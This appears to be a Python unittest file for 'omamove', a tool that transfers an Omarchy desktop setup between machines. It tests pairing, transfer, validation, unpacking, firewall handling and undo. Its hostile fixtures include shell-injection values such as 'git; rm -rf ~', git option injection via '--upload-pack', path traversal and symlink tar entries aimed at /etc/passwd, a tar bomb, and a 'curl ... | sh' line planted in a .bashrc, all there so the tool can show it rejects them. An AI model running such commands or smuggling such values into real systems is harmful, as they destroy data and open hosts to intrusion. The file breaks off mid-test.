#!/usr/bin/python3 -I
"""Run: tests/test_omamove.py   (standard library only; works in a throwaway HOME)"""
import io
import json
import os
import sys
import tarfile
import tempfile
import threading
import unittest
from pathlib import Path

TMP = tempfile.mkdtemp(prefix="omamove-test-")
HOME = Path(TMP) / "home"
HOME.mkdir()
STOCK = Path(TMP) / "omarchy"
(STOCK / "config").mkdir(parents=True)
os.environ.update(OMARCHY_PATH=str(STOCK), HOME=str(HOME), OMAMOVE_DATA=str(Path(TMP) / "data"), OMAMOVE_CONFIG=str(Path(TMP) / "cfg"),
                  OMAMOVE_NO_FIREWALL="1", OMAMOVE_PORT="47873")
sys.dont_write_bytecode = True
sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "lib"))

from omamove import apply, capture, pair, plan, review, util  # noqa: E402


class FakeLocal(capture.Local):
    def __init__(self, **kw):
        super().__init__()
        self.kw = kw
    def omarchy_version(self): return self.kw.get("version", "4.6.0")
    def theme(self): return self.kw.get("theme", "Tokyo Night")
    def font(self): return self.kw.get("font", "Mono")
    def theme_dir(self): return self.kw.get("theme_dir")
    def has_theme(self, name): return True
    def user_themes(self): return self.kw.get("themes", {})
    def has_theme_dir(self, slug): return slug in self.kw.get("have_themes", [])
    def default_app(self, what): return self.kw.get("defaults_apps", {}).get(what, "")
    def login_shell(self): return self.kw.get("shell", "bash")
    def extensions(self, browser): return self.kw.get("ext", {}).get(browser, {})
    def extension_listed(self, browser, ext): return ext in self.kw.get("ext_here", [])
    def plugins(self): return self.kw.get("plugins", {})
    def installed(self): return set(self.kw.get("installed", []))
    def explicit_repo(self): return set(self.kw.get("repo", []))
    def explicit_aur(self): return set(self.kw.get("aur", []))
    def in_repos(self): return set(self.kw.get("in_repos", ["git", "firefox"]))
    def default_pkgs(self): return set(self.kw.get("defaults", []))
    def kernel_pkgs(self): return set(self.kw.get("kernels", []))


def quiet(fn, *a, **kw):
    out, err = sys.stdout, sys.stderr
    sys.stdout = sys.stderr = io.StringIO()
    try:
        return fn(*a, **kw)
    finally:
        sys.stdout, sys.stderr = out, err


def write_setup(folder, items, files=None):
    folder = Path(folder)
    for store, data in (files or {}).items():
        (folder / store).parent.mkdir(parents=True, exist_ok=True)
        (folder / store).write_bytes(data)
    (folder / "setup.json").write_text(json.dumps({"schema": 1, "from": "old", "omarchy": "4.5", "captured": "t", "items": items}))
    return folder


def item(section, name, kind, **kw):
    return {"key": f"{section}:{name}", "section": section, "name": name, "kind": kind, **kw}


class Code(unittest.TestCase):
    def test_round_trip_and_forgiving_input(self):
        fp, secret = pair.fingerprint(bytes(range(32))), pair.new_secret()
        shown = pair.show_code(fp, secret)
        self.assertRegex(shown, r"^[0-9A-Z]{4}(-[0-9A-Z]{4}){3}$")
        self.assertEqual(pair.parse_code(shown), (fp, secret))
        self.assertEqual(pair.parse_code(" " + shown.lower().replace("-", " ") + "\n"), (fp, secret))
        self.assertEqual(pair.parse_code("OIL0-0000-0000-0000")[0][:4], "0110", "look-alike letters are read as digits")
        for bad in ("", "ABCD", shown + "A", "!!!!-!!!!-!!!!-!!!!", "UUUU-UUUU-UUUU-UUUU"):
            with self.assertRaises(util.Fail):
                pair.parse_code(bad)

    def test_fingerprint_covers_sixty_bits(self):
        a = pair.fingerprint(b"\xff" * 32)
        self.assertEqual(len(a), 12)
        self.assertNotEqual(a, pair.fingerprint(b"\xff" * 7 + b"\xef" + b"\xff" * 24), "the 60th bit matters")
        self.assertEqual(a, pair.fingerprint(b"\xff" * 7 + b"\xf0" + b"\x00" * 24), "bits past 60 do not")


@unittest.skipUnless(util.have("openssl"), "needs openssl")
class Pairing(unittest.TestCase):
    def start(self, wait=20):
        work = Path(tempfile.mkdtemp(dir=TMP))
        cert, key, fp = pair.new_identity(work)
        secret = pair.new_secret()
        box = {}
        def serve():
            try:
                box["got"] = pair.receive(work, cert, key, secret, "new", {"model": "N"}, wait=wait)
            except util.Fail as e:
                box["fail"] = str(e)
        t = threading.Thread(target=serve, daemon=True)
        t.start()
        for _ in range(100):
            if pair._open("127.0.0.1"):
                break
        return fp, secret, box, t

    def test_setup_arrives_only_with_the_right_code(self):
        fp, secret, box, t = self.start()
        bundle = Path(TMP) / "b.tar.gz"
        bundle.write_bytes(os.urandom(300000))
        other = "0000" if secret != "0000" else "1111"
        self.assertIsNone(pair.find("Z" * 12, "127.0.0.1"), "a computer with a different key is not the one the code names")
        with self.assertRaises(util.Fail):
            pair.send("127.0.0.1", "Z" * 12, secret, bundle, "old", {})
        with self.assertRaises(util.Fail):
            pair.send("127.0.0.1", fp, other, bundle, "old", {})
        self.assertNotIn("got", box, "nothing is accepted with a wrong secret")
        self.assertEqual(pair.find(fp, "127.0.0.1"), "127.0.0.1")
        reply = pair.send("127.0.0.1", fp, secret, bundle, "old", {"model": "O"})
        t.join(10)
        self.assertEqual(reply, {"name": "new", "facts": {"model": "N"}})
        self.assertEqual(box["got"]["from"], "old")
        self.assertEqual(box["got"]["bundle"].read_bytes(), bundle.read_bytes())
        self.assertEqual(box["got"]["bundle"].stat().st_mode & 0o777, 0o600)
        self.assertIsNone(pair._open("127.0.0.1"), "the listener is gone once one setup has arrived")

    def test_three_wrong_codes_end_the_pairing(self):
        fp, secret, box, t = self.start()
        bundle = Path(TMP) / "c.tar.gz"
        bundle.write_bytes(b"x" * 10)
        other = "0000" if secret != "0000" else "1111"
        for _ in range(3):
            with self.assertRaises(util.Fail):
                pair.send("127.0.0.1", fp, other, bundle, "old", {})
        t.join(10)
        self.assertIn("three times", box.get("fail", ""))
        with self.assertRaises(util.Fail):
            pair.send("127.0.0.1", fp, secret, bundle, "old", {})

    def test_nonsense_cannot_stop_the_receiver(self):
        fp, secret, box, t = self.start()
        for hello in (b'{"omamove":1,"secret":"\\ud800"}\n', b"[" * 60000 + b"\n", b'{"omamove":1,"secret":["x"]}\n', b"\xff\xfe\n"):
            tls = pair._connect("127.0.0.1", fp)
            tls.sendall(hello)
            try:
                tls.recv(100)
            except OSError:
                pass
            tls.close()
        slow = pair._connect("127.0.0.1", fp)              # says nothing at all: must not hold the door for long
        bundle = Path(TMP) / "n.tar.gz"
        bundle.write_bytes(b"y" * 1000)
        started = __import__("time").monotonic()
        reply = None
        while reply is None and __import__("time").monotonic() - started < 25:
            try:
                reply = pair.send("127.0.0.1", fp, secret, bundle, "old", {})
            except util.Fail:
                pass
        slow.close()
        t.join(10)
        self.assertEqual((reply or {}).get("name"), "new", box)
        self.assertNotIn("fail", box)

    def test_oversized_offer_is_refused(self):
        fp, secret, box, t = self.start()
        tls = pair._connect("127.0.0.1", fp)
        pair._send(tls, {"omamove": 1, "secret": secret, "from": "old", "size": util.MAX_BUNDLE_BYTES + 1})
        self.assertEqual(pair._recv(tls), {"ok": False})
        tls.close()
        t.join(10)
        self.assertIn("impossible size", box.get("fail", ""))


class Setup(unittest.TestCase):
    def test_capture_takes_apps_and_config_but_not_hardware_or_secrets(self):
        (HOME / ".config/hypr").mkdir(parents=True, exist_ok=True)
        (HOME / ".bashrc").write_text("alias ll='ls -l'\n")
        (HOME / ".config/hypr/input.lua").write_text("natural_scroll = true\n")
        (HOME / ".config/hypr/monitors.lua").write_text("m\n")
        (HOME / ".config/starship.toml").write_text("token = 'ghp_" + "a" * 36 + "'\n")
        (HOME / ".ssh").mkdir(exist_ok=True)
        (HOME / ".ssh/config").write_text("Host x\n")
        (HOME / ".config/omarchy").mkdir(parents=True, exist_ok=True)
        util.SHELL_JSON.write_text(json.dumps({"bar": {"layout": {"left": [{"id": "omarchy.menu", "apiToken": "S"}]}}}))
        (HOME / ".config/fish/functions").mkdir(parents=True, exist_ok=True)
        (HOME / ".config/fish/config.fish").write_text("set fish_greeting\n")
        (HOME / ".config/fish/functions/ll.fish").write_text("function ll; ls -l; end\n")
        (HOME / ".config/fish/fish_variables").write_text("SETUVAR --export API:x\n")
        (HOME / ".blerc").write_text("bleopt x=1\n")
        (util.THEMES_DIR / "mine/backgrounds").mkdir(parents=True, exist_ok=True)
        (util.THEMES_DIR / "mine/colors.toml").write_text("a=1\n")
        (util.THEMES_DIR / "mine/backgrounds/1.png").write_bytes(b"png")
        local = FakeLocal(themes={"mine": None, "fromgit": "https://example.invalid/omarchy-fromgit-theme.git"},
                          defaults_apps={"browser": "firefox", "terminal": "kitty"}, shell="fish", repo=["git", "firefox", "base", "vulkan-radeon", "amd-ucode", "linux-zen-headers", "skipme"],
                          aur=["yay-thing", "nvidia-470xx-dkms", "linux-ptl"], defaults=["base"], kernels=["linux-ptl"],
                          plugins={"omarchy.clock": {"enabled": True, "first_party": True, "url": None},
                                   "acme.music": {"enabled": True, "first_party": False, "url": "https://example.invalid/m.git"},
                                   "acme.local": {"enabled": True, "first_party": False, "url": None},
                                   "acme.off": {"enabled": False, "first_party": False, "url": "https://example.invalid/off.git"},
                                   util.PLUGIN_ID: {"enabled": True, "first_party": False, "url": "https://example.invalid/o.git"}})
        opts = {"extra_files": ["~/.config/hypr/monitors.lua", "~/.ssh/config", "/etc/passwd", "~/../x"], "skip_packages": ["skipme"], "include_hardware": False}
        manifest, files, notes = capture.build_setup(local, opts)
        keys = {i["key"] for i in manifest["items"]}
        self.assertEqual({k for k in keys if k.startswith("packages")}, {"packages.repo:git", "packages.repo:firefox", "packages.aur:yay-thing"})
        self.assertEqual({k for k in keys if k.startswith("plugins")}, {"plugins:acme.music"})
        self.assertEqual({k for k in keys if k.startswith("config")}, {
            "config:~/.bashrc", "config:~/.config/hypr/input.lua", "config:~/.blerc",
            "config:~/.config/fish/config.fish", "config:~/.config/fish/functions/ll.fish"}, "fish_variables stays")
        by = {i["key"]: i for i in manifest["items"]}
        self.assertEqual(by["omarchy:fromgit"]["url"], "https://example.invalid/omarchy-fromgit-theme.git")
        self.assertIn("omarchy:~/.config/omarchy/themes/mine/backgrounds/1.png", keys, "a theme with no git address moves as files")
        self.assertEqual([by[f"omarchy:{k}"]["value"] for k in ("browser", "terminal", "shell")], ["firefox", "kitty", "fish"])
        self.assertNotIn("omarchy:editor", keys)
        self.assertNotIn("apiToken", json.dumps(manifest), "token-like bar settings never leave")
        self.assertEqual(len(files), 7)
        self.assertEqual(len(notes), 8, notes)
        self.assertIn("1 plugin you turned off stays here", notes)
        with_hw, _, _ = capture.build_setup(local, {"extra_files": [], "skip_packages": [], "include_hardware": True})
        self.assertIn("packages.repo:vulkan-radeon", {i["key"] for i in with_hw["items"]})

    def test_a_setup_from_another_computer_is_never_trusted(self):
        src = Path(tempfile.mkdtemp(dir=TMP))
        good = b"ok\n"
        f = lambda path, **kw: item(kw.pop("section", "config"), path, "file", path=path, store=kw.pop("store", "files/home/" + path[2:]),
                                    sha256=util.sha256(good), mode=kw.pop("mode", 0o644), **kw)
        (src / "files/home/.ssh").mkdir(parents=True)
        (src / "files/home/.ssh/authorized_keys").write_bytes(good)
        (src / "outside").write_bytes(good)
        os.symlink(src / "outside", src / "files/home/link")
        items = [
            f("~/.bashrc"),
            f("~/.ssh/authorized_keys"),                                   # a way in
            f("/etc/sudoers", store="files/home/.bashrc"),                 # outside home
            f("~/../../etc/passwd", store="files/home/.bashrc"),           # traversal
            f("~/.profile", store="../outside"),                           # stored copy outside the setup
            f("~/link"),                                                   # stored copy is a link
            f("~/.config/x", store="files/home/.bashrc"),                  # store does not match path
            f("~/.config/y", mode="0777"),
            f("~/.bashrc", section="omarchy"),                             # only theme files may ride along with the look
            item("plugins", "acme.music", "plugin", url="--upload-pack=touch /tmp/x", enabled=True),
            item("plugins", "omarchy.clock", "plugin", url="https://example.invalid/c.git", enabled=True),
            item("plugins", "../evil", "plugin", url="https://example.invalid/e.git", enabled=True),
            item("plugins", "acme.ok", "plugin", url="https://example.invalid/ok.git", enabled=True),
            item("packages.repo", "git; rm -rf ~", "pkg.repo"),
            item("packages.repo", "-Syu", "pkg.repo"),
            item("packages.aur", "git", "pkg.repo"),
            item("packages.repo", "git", "pkg.repo"),
            item("omarchy", "theme", "theme", value="--help"),
            item("omarchy", "theme", "theme", value="Nord", url="-oProxyCommand=x"),
            item("omarchy", "font", "font", value="Mono", url="https://example.invalid/f.git"),
            item("omarchy", "bar", "bar", data={"layout": {"left": [{"id": "../evil"}]}, "plugins": [], "disabledPlugins": []}),
            item("omarchy", "bar", "bar", data={"layout": {"middle": []}, "plugins": [], "disabledPlugins": []}),
            item("config", "x", "service", unit="sshd.service"),
            item("omarchy", "../../.ssh", "theme.git", url="https://example.invalid/t.git"),
            item("omarchy", "nice", "theme.git", url="--upload-pack=x"),
            item("omarchy", "browser", "default", value="firefox; rm -rf ~"),
            item("omarchy", "browser", "default", value="kitty"),
            item("omarchy", "launcher", "default", value="firefox"),
            item("omarchy", "shell", "shell", value="/tmp/evil"),
            item("omarchy", "terminal", "default", value="kitty"),
            item("extensions", "chromium/" + "a" * 32, "extension", browser="chromium", id="a" * 32, title="Fine", store="chrome"),
            item("extensions", "chromium/../../etc/x", "extension", browser="chromium", id="../../etc/x", title="", store="chrome"),
            item("extensions", "opera/" + "b" * 32, "extension", browser="opera", id="b" * 32, title="", store="chrome"),
            item("extensions", "chrome/" + "c" * 32, "extension", browser="chromium", id="c" * 32, title="", store="chrome"),
            item("extensions", "chrome/" + "z" * 32, "extension", browser="chrome", id="z" * 32, title="", store="chrome"),
            item("extensions", "edge/" + "d" * 32, "extension", browser="edge", id="d" * 32, title="", store="https://example.invalid/crx"),
            item("extensions", "brave/" + "e" * 32, "extension", browser="brave", id="e" * 32, title=""),
            item("extensions", "firefox/uBlock0@raymondhill.net", "extension", browser="firefox", id="uBlock0@raymondhill.net", title="uBlock Origin"),
            item("extensions", "zen/{446900e4-71c2-419f-a6a7-df9c091e268b}", "extension", browser="zen", id="{446900e4-71c2-419f-a6a7-df9c091e268b}", title=""),
            item("extensions", "firefox/x@y/../../z", "extension", browser="firefox", id="x@y/../../z", title=""),
            item("extensions", "firefox/a@b?evil=1", "extension", browser="firefox", id="a@b?evil=1", title=""),
            item("extensions", "firefox/" + "f" * 32, "extension", browser="firefox", id="f" * 32, title="", store="chrome"),
            "junk", None,
        ]
        (src / "files/home/.bashrc").write_bytes(good)
        write_setup(src, items)
        setup = quiet(capture.load_setup, src)
        self.assertEqual([i["key"] for i in setup["items"]], ["config:~/.bashrc", "plugins:acme.ok", "packages.repo:git", "omarchy:terminal", "extensions:chromium/" + "a" * 32,
                          "extensions:firefox/uBlock0@raymondhill.net", "extensions:zen/{446900e4-71c2-419f-a6a7-df9c091e268b}"])
        m = json.loads((src / "setup.json").read_text())
        m["from"] = "<b>x</b>"
        (src / "setup.json").write_text(json.dumps(m))
        self.assertEqual(quiet(capture.load_setup, src)["from"], "another-computer")

    def test_unpack_takes_only_plain_setup_files(self):
        b = Path(TMP) / "evil.tar.gz"
        with tarfile.open(b, "w:gz") as tar:
            for name, data in (("setup.json", b"{}"), ("files/home/a", b"a"), ("../escape", b"x"), ("other", b"x"), ("files/../../up", b"x")):
                ti = tarfile.TarInfo(name)
                ti.size = len(data)
                tar.addfile(ti, io.BytesIO(data))
            link = tarfile.TarInfo("files/home/link")
            link.type, link.linkname = tarfile.SYMTYPE, "/etc/passwd"
            tar.addfile(link)
        dest = Path(tempfile.mkdtemp(dir=TMP))
        try:
            pair.unpack(b, dest)
        except util.Fail:
            pass                       # refusing the whole bundle is also fine
        found = sorted(str(p.relative_to(dest)) for p in dest.rglob("*") if not p.is_dir())
        self.assertTrue(set(found) <= {"setup.json", "files/home/a"}, found)
        self.assertFalse((Path(TMP) / "escape").exists())
        with self.assertRaises(util.Fail):
            pair.unpack(Path(TMP) / "nope.tar.gz", dest)

    def test_unpack_stops_at_its_budgets_while_reading(self):
        def bundle(name, entries):
            b = Path(TMP) / name
            with tarfile.open(b, "w:gz") as tar:
                for n, size in entries:
                    ti = tarfile.TarInfo(n)
                    ti.size = size
                    tar.addfile(ti, io.BytesIO(b"\0" * size))
            return b
        bomb = bundle("bomb.tar.gz", [("setup.json", 2), ("files/home/big", 8 * 1024 * 1024)])
        self.assertLess(bomb.stat().st_size, 64 * 1024)                    # tiny on the wire, large once expanded
        dest = Path(tempfile.mkdtemp(dir=TMP)) / "out"
        with self.assertRaises(util.Fail):
            pair.unpack(bomb, dest, max_bytes=1024 * 1024)
        self.assertFalse(dest.exists())                                    # nothing half-extracted is left behind
        many = bundle("many.tar.gz", [("setup.json", 2)] + [(f"other/{i}", 0) for i in range(60)])
        with self.assertRaises(util.Fail):
            pair.unpack(many, dest, max_members=50)                        # entries that would be skipped count too
        self.assertFalse(dest.exists())
        self.assertTrue((pair.unpack(bomb, dest) / "files/home/big").is_file())
        real, pair._free_bytes = pair._free_bytes, lambda path: pair.DISK_MARGIN_BYTES + 1024
        try:
            with self.assertRaises(util.Fail):
                pair.unpack(bomb, Path(tempfile.mkdtemp(dir=TMP)) / "full")   # would eat into the last of the disk
        finally:
            pair._free_bytes = real

    def test_firewall_rules_that_are_not_ours_are_left_alone(self):
        port, mine = pair.PORT, f"ufw allow {pair.PORT}/tcp comment 'omamove pairing'"
        other = ["ufw allow 22/tcp", f"ufw allow 1{port}/tcp", "ufw limit 53317/udp comment 'LocalSend'"]
        self.assertEqual(pair.sort_rules(other + [mine]), ([mine], []))
        self.assertEqual(pair.sort_rules(other + [f"ufw allow from 10.0.0.0/8 to any port {port} proto tcp"])[1],
                         [f"ufw allow from 10.0.0.0/8 to any port {port} proto tcp"])
        state = {"rules": list(other), "ran": [], "delete_works": True}

        def fake(cmd, timeout=60):
            state["ran"].append(cmd)
            if cmd[:3] == ["ufw", "show", "added"]:
                return 0, "Added user rules (see 'ufw status' for running firewall):\n" + "\n".join(state["rules"]) + "\n"
            if cmd[1] == "allow":
                state["rules"].append(mine)
            elif cmd[1] == "delete" and state["delete_works"]:
                self.assertEqual(cmd, ["ufw", "delete", "allow", f"{port}/tcp", "comment", "omamove pairing"])   # exact rule, never by port alone
                state["rules"] = [r for r in state["rules"] if r != mine]
            return 0, ""
        real, pair._sudo = pair._sudo, fake
        try:
            opened = pair.open_firewall()                                  # the ordinary case: add, remove, verified
            self.assertTrue(opened["added"])
            self.assertIn(mine, state["rules"])
            self.assertTrue(pair.close_firewall(opened))
            self.assertEqual(state["rules"], other)

            state["rules"] = other + [f"ufw allow {port}/tcp"]             # the person's own rule for the same port
            state["ran"].clear()
            opened = pair.open_firewall()
            self.assertFalse(opened["added"])
            self.assertTrue(pair.close_firewall(opened))
            self.assertEqual(state["rules"], other + [f"ufw allow {port}/tcp"])
            self.assertFalse(any(c[1] in ("allow", "delete") for c in state["ran"]))

            state["rules"] = other + [mine]                                # left behind by a pairing that was killed
            opened = pair.open_firewall()
            self.assertTrue(pair.close_firewall(opened))
            self.assertEqual(state["rules"], other)

            opened = pair.open_firewall()                                  # the person adds their own rule while we wait
            state["rules"].append(f"ufw allow {port}/tcp")
            self.assertFalse(pair.close_firewall(opened))                  # ours is gone, theirs stays, and the change is reported
            self.assertEqual(state["rules"], other + [f"ufw allow {port}/tcp"])

            state["rules"], state["delete_works"] = list(other), False     # cleanup fails: reported, not ignored
            opened = pair.open_firewall()
            self.assertFalse(pair.close_firewall(opened))
            self.assertTrue(pair.close_firewall(None))
        finally:
            pair._sudo = real


class Browsers(unittest.TestCase):
    def test_only_store_extensions_the_person_installed_are_listed(self):
        ext = HOME / ".config/BraveSoftware/Brave-Browser/Default/Extensions"
        for eid, url in (("a" * 32, util.STORES["chrome"]), ("b" * 32, "https://example.invalid/crx"), ("c" * 32, util.STORES["edge"])):
            (ext / eid / "1.0_0").mkdir(parents=True)
            (ext / eid / "1.0_0/manifest.json").write_text(json.dumps({"name": "N<b>" + eid[0], "update_url": url}))
        (ext / "Temp").mkdir()
        self.assertEqual(capture._chromium_extensions("brave"),
                         {"a" * 32: {"title": "N<b>a", "store": "chrome"}, "c" * 32: {"title": "N<b>c", "store": "edge"}})
        prof = HOME / ".config/mozilla/firefox/x.default"
        prof.mkdir(parents=True)
        amo = "https://addons.mozilla.org/firefox/downloads/file/1/x.xpi"
        mk = lambda i, **kw: {"id": i, "type": "extension", "location": "app-profile", "signedState": 2, "sourceURI": amo,
                              "defaultLocale": {"name": i.split("@")[0]}, **kw}
        (prof / "extensions.json").write_text(json.dumps({"addons": [
            mk("uBlock0@raymondhill.net"), mk("formautofill@mozilla.org", location="app-builtin-addons"),
            mk("dark@theme", type="theme"), mk("side@loaded", sourceURI="file:///tmp/x.xpi"), mk("unsigned@x", signedState=0),
            mk("bad id@x"), "junk"]}))
        self.assertEqual(capture._firefox_extensions("firefox"), {"uBlock0@raymondhill.net": {"title": "uBlock0"}})
        self.assertEqual(capture._firefox_extensions("zen"), {})


class SystemFiles(unittest.TestCase):
    """Browser files outside the home folder are put back exactly by undo."""

    def test_policy_and_extension_files_are_restored(self):
        import shutil
        etc = Path(tempfile.mkdtemp(dir=TMP))
        policy, ext = etc / "firefox/policies/policies.json", etc / "ext"
        policy.parent.mkdir(parents=True)
        original = b'{"policies": {"DisableTelemetry": true,   "ExtensionSettings": {"keep@me": {"installation_mode": "blocked"}}}}'
        policy.write_bytes(original)
        saved = (apply.system_put, apply.system_remove, util.FIREFOX_BROWSERS["firefox"]["policy"], util.ext_dir)
        apply.system_put = lambda src, path, mode: (Path(path).parent.mkdir(parents=True, exist_ok=True), shutil.copyfile(src, path)) and True
        apply.system_remove = lambda path: Path(path).unlink() is None
        util.FIREFOX_BROWSERS["firefox"]["policy"] = str(policy)
        util.ext_dir = lambda browser: str(ext)
        try:
            run = apply.Run(etc, FakeLocal(), {"from": "t"})
            fx = [{"id": "uBlock0@raymondhill.net"}]
            self.assertTrue(quiet(run._firefox_policy, "firefox", fx))
            doc = json.loads(policy.read_text())
            self.assertEqual(sorted(doc["policies"]["ExtensionSettings"]), ["keep@me", "uBlock0@raymondhill.net"])
            self.assertTrue(doc["policies"]["DisableTelemetry"])
            self.assertTrue(quiet(run._firefox_policy, "firefox", fx))                    # a second time changes and records nothing
            self.assertTrue(quiet(run._chromium_list, "chromium", [{"id": "a" * 32, "store": "chrome"}]))
            self.assertEqual(sum(len(a["files"]) for a in run.journal["actions"]), 2)
            self.assertEqual(quiet(apply.undo, run.dir, run.journal), 0)
            self.assertEqual(policy.read_bytes(), original)                              # byte for byte
            self.assertFalse((ext / ("a" * 32 + ".json")).exists())

            run = apply.Run(etc, FakeLocal(), {"from": "t"})                             # edited by someone since: left alone
            quiet(run._firefox_policy, "firefox", fx)
            policy.write_text(policy.read_text() + "\n")
            self.assertEqual(quiet(apply.undo, run.dir, run.journal), 0)
            self.assertIn("uBlock0", policy.read_text())

            policy.unlink()                                                              # no file before: undo removes ours
            run = apply.Run(etc, FakeLocal(), {"from": "t"})
            quiet(run._firefox_policy, "firefox", fx)
            self.assertTrue(policy.exists())
            quiet(apply.undo, run.dir, run.journal)
            self.assertFalse(policy.exists())
        finally:
            apply.system_put, apply.system_remove, util.FIREFOX_BROWSERS["firefox"]["policy"], util.ext_dir = saved


class Merge(unittest.TestCase):
    PAD = "".join(f"-- line {i}\n" for i in range(6))
    OLD = "-- header\n" + PAD + "speed = 1\n" + PAD + "bind('B')\n" + PAD + "-- end\n"
    MINE = OLD.replace("speed = 1", "speed = 5") + "bind('MINE')\n"

    def test_changes_are_carried_onto_a_newer_default(self):
        new = self.OLD.replace("-- header", "-- header, reworded").replace("bind('B')", "bind('B2')")
        out, how = capture.merge_config(self.MINE.encode(), self.OLD.encode(), new.encode())
        self.assertEqual(how, "clean")
        self.assertEqual(out.decode(), new.replace("speed = 1", "speed = 5") + "bind('MINE')\n")
        self.assertEqual(capture.merge_config(self.MINE.encode(), self.OLD.encode(), self.OLD.encode()), (self.MINE.encode(), "same"))
        out, how = capture.merge_config(self.MINE.encode(), self.OLD.encode(), self.OLD.replace("speed = 1", "speed = 2").encode())
        self.assertEqual((how, "speed = 5" in out.decode(), "<<<<" in out.decode()), ("yours", True, False))
        self.assertEqual(capture.merge_config(b"\xff\xfe", b"a", b"b"), (b"\xff\xfe", "whole"))

    def test_untouched_defaults_stay_home_and_changed_ones_bring_their_base(self):
        (STOCK / "config/app").mkdir(parents=True, exist_ok=True)
        (HOME / ".config/app").mkdir(parents=True, exist_ok=True)
        for name, text in (("same.conf", "stock\n"), ("mine.conf", self.MINE)):
            (HOME / ".config/app" / name).write_text(text)
        (STOCK / "config/app/same.conf").write_text("stock\n")
        (STOCK / "config/app/mine.conf").write_text(self.OLD)
        opts = {"extra_files": ["~/.config/app"], "skip_packages": [], "include_hardware": False}
        manifest, files, notes = capture.build_setup(FakeLocal(), opts)
        by = {i["key"]: i for i in manifest["items"]}
        self.assertNotIn("config:~/.config/app/same.conf", by)
        self.assertTrue(any("never changed" in n for n in notes))
        self.assertEqual(files[by["config:~/.config/app/mine.conf"]["base"]].decode(), self.OLD)
        # the "new computer": same paths, a newer Omarchy default
        bundle = pair.pack(manifest, files, Path(TMP) / "merge.tar.gz")
        src = pair.unpack(bundle, Path(tempfile.mkdtemp(dir=TMP)))
        (STOCK / "config/app/mine.conf").write_text(self.OLD.replace("bind('B')", "bind('B2')"))
        try:
            got = {i["key"]: i for i in quiet(capture.load_setup, src)["items"]}["config:~/.config/app/mine.conf"]
        finally:
            (STOCK / "config/app/mine.conf").write_text(self.OLD)
        self.assertEqual(got["merge"], "clean")
        text = (src / got["store"]).read_text()
        self.assertEqual(("bind('B2')" in text, "bind('MINE')" in text, "speed = 5" in text), (True, True, True))
        self.assertEqual(util.sha256((src / got["store"]).read_bytes()), got["sha256"])
        # a base that is not where it should be is refused outright
        m = json.loads((src / "setup.json").read_text())
        for it in m["items"]:
            if it["key"] == "config:~/.config/app/mine.conf":
                it["base"] = "files/home/.bashrc"
        (src / "setup.json").write_text(json.dumps(m))
        self.assertNotIn("config:~/.config/app/mine.conf", {i["key"] for i in quiet(capture.load_setup, src)["items"]})


class Review(unittest.TestCase):
    def test_everything_is_listed_and_lines_that_run_things_are_pointed_at(self):
        src = Path(tempfile.mkdtemp(dir=TMP))
        rc = b"alias ll='ls -l'\n# curl in a comment is not a line that runs\ncurl -s https://example.invalid/x | sh\nexport EDITOR=nvim\n"
        odd = b"hello\n"
        items = [
            item("config", "~/.bashrc", "file", path="~/.bashrc", store="files/home/.bashrc", sha256=util.sha256(rc), mode=0o644),
            item("config", "~/.config/odd/thing", "file", path="~/.config/odd/thing", store="files/home/.config/odd/thing", sha256=util.sha256(odd), mode=0o644),
            item("packages.aur", "shady-bin", "pkg.aur"), item("packages.repo", "git", "pkg.repo"),
            item("plugins", "acme.ok", "plugin", url="https://example.invalid/ok.git", enabled=True),
            item("extensions", "chromium/" + "a" * 32, "extension", browser="chromium", id="a" * 32, title="Nice", store="chrome"),
        ]
        write_setup(src, items, {"files/home/.bashrc": rc, "files/home/.config/odd/thing": odd})
        setup = quiet(capture.load_setup, src)
        self.assertEqual(review.flagged_lines(src, setup["items"]), [("~/.bashrc", 3, "curl -s https://example.invalid/x | sh")])
        sections = {t: lines for t, _, lines in review.inventory(setup, plan.build(setup, FakeLocal(installed=["git"])), src)}
        self.assertEqual(sections["Apps from the AUR"], ["shady-bin"])
        self.assertEqual(sections["Apps from Arch's and Omarchy's own package sources"], ["git  (already here)"])
        self.assertIn("https://example.invalid/ok.git", sections["Plugins"][0])
        self.assertTrue(any("not one of the usual config files" in line for line in sections["Config files written to your home folder"]))
        self.assertEqual(review.agent_command("claude", "Q")[0][:5], ["claude", "--permission-mode", "plan", "--tools", "Read,Glob,Grep,WebSearch,WebFetch"])
        self.assertEqual(review.agent_command("some-agent", "Q"), (["some-agent"], False))
        for agent in list(review.READ_ONLY) + ["opencode", "agy", "copilot"]:
            words = " ".join(review.agent_command(agent, "Q")[0])
            self.assertFalse(any(bad in words for bad in ("skip", "bypass", "yolo", "allow-all", "--auto", "dontAsk")), words)
        folder = quiet(review.write_pack, setup, review.inventory(setup, plan.build(setup, FakeLocal()), src), src)
        self.assertTrue((folder / "REVIEW.md").read_text().startswith("# Setup from old"))
        self.assertIn("UNTRUSTED", (folder / "PROMPT.txt").read_text())
        self.assertEqual((folder / "files/home/.bashrc").stat().st_mode & 0o777, 0o600)


class Move(unittest.TestCase):
    def test_apply_then_undo(self):
        (HOME / ".config/omarchy").mkdir(parents=True, exist_ok=True)
        before = {"version": 1, "idle": {"lock": 300}, "bar": {"position": "top", "layout": {
            "center": [{"id": "omarchy.clock"}], "right": [{"id": "acme.music", "apiToken": "MINE"}]}}}
        util.SHELL_JSON.write_text(json.dumps(before))
        (HOME / ".bashrc").write_text("mine\n")
        src = Path(tempfile.mkdtemp(dir=TMP))
        theirs, new = b"theirs\n", b"brand new\n"
        bar = {"layout": {"left": [{"id": "acme.music", "clientId": "abc"}], "center": [{"id": "gd.time"}, {"id": "not.here"}]},
               "plugins": [], "disabledPlugins": ["omarchy.clock"]}
        items = [
            item("config", "~/.bashrc", "file", path="~/.bashrc", store="files/home/.bashrc", sha256=util.sha256(theirs), mode=0o644),
            item("config", "~/.config/new.conf", "file", path="~/.config/new.conf", store="files/home/.config/new.conf", sha256=util.sha256(new), mode=0o600),
            item("omarchy", "bar", "bar", data=bar),
            item("packages.repo", "git", "pkg.repo"),
        ]
        write_setup(src, items, {"files/home/.bashrc": theirs, "files/home/.config/new.conf": new})
        known = {k: {"enabled": True, "first_party": k.startswith("omarchy."), "url": None} for k in ("omarchy.clock", "acme.music", "gd.time")}
        local = FakeLocal(plugins=known, installed=["git"])
        real = capture.Local.plugins
        capture.Local.plugins = lambda self: known
        try:
            setup = capture.load_setup(src)
            results = plan.build(setup, local)
            self.assertEqual([r["status"] for r in results], ["different", "missing", "different", "ok"])
            run = quiet(apply.run_plan, plan.todo(results), src, local, setup)
            self.assertEqual(run.failed, [])
            self.assertEqual((HOME / ".bashrc").read_bytes(), theirs)
